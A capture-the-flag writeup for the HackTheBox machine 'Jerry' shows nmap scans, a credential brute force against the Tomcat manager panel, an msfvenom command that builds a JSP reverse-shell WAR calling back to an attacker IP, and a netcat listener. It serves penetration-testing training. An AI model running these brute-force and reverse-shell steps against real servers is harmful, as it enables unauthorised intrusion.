---
title: "Jerry HackTheBox Writeup: Tomcat Credentials and WAR Deployment"
description: >-
  Jerry HackTheBox Easy Windows machine writeup covering Information Leakage,
  Abusing Tomcat (Intrusion and Privilege Escalation), with practical
  enumeration, exploitation, foothold, and privilege escal
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - jerry
  - information-leakage
  - penetration-testing
  - privilege-escalation
---

# Jerry

{% embed url="https://app.hackthebox.com/machines/Jerry" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage
* Abusing Tomcat (Intrusion and Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (998).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (999).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -min-rate 5000 -Pn 10.10.10.95 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1000).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1001).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p8080 10.10.10.95 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1002).png" alt=""><figcaption></figcaption></figure>

## Port 8080 - Tomcat

Port 8080 hosts a server **Apache Tomcat**. An analysis with `whatweb` reveals the **7.0.88** version, known to be vulnerable.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1003).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (1004).png" alt=""><figcaption></figcaption></figure>

### Information Leakage

**Connect to the Administrative Panel**

<figure><img src="../../../.gitbook/assets/image (1005).png" alt=""><figcaption></figcaption></figure>

We try to access the `/manager/html` panel with default credentials (e.g. `admin:admin`), but this fails.

{% embed url="https://github.com/bl4de/security-tools/blob/master/apache-tomcat-login-bruteforce.py" %}

/_/_ Brute Force Attack on Identifiers/_/_

We use the SecLists `tomcat-betterdefaultpasslist.txt` dictionary to perform a raw force attack on the credentials:

To automate this task, we use a Python script:

```bash
python3 apache-tomcat-login-bruteforce.py -H 10.10.10.95 -p 8080 -P http
```

**Result:** Valid credentials found are:/ `tomcat:s3cret`

<figure><img src="../../../.gitbook/assets/image (1006).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1007).png" alt=""><figcaption></figcaption></figure>

### Vulnerability Tomcat:

**1. Generation of a WAR File:**/ We use `msfvenom` to create a WAR file containing an inverted shell:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=443 -f war -o reverse.war
```

<figure><img src="../../../.gitbook/assets/image (1008).png" alt=""><figcaption></figcaption></figure>

**2. Deployment via Manager Tomcat:**/ We upload the WAR file to the `/manager/html` panel.

<figure><img src="../../../.gitbook/assets/image (1009).png" alt="" width="563"><figcaption></figcaption></figure>

**3. Listen to the Inverse Shell:**/ We set up a lister to capture the inverted connection:

```bash
rlwrap nc -nlvp 443
```

By running the deployed file (`/reverse`), we get an interactive shell on the target machine.

<figure><img src="../../../.gitbook/assets/image (1010).png" alt=""><figcaption></figcaption></figure>

### Flags user.txt + root.txt :)

<figure><img src="../../../.gitbook/assets/image (1011).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1012).png" alt="" width="509"><figcaption></figcaption></figure>
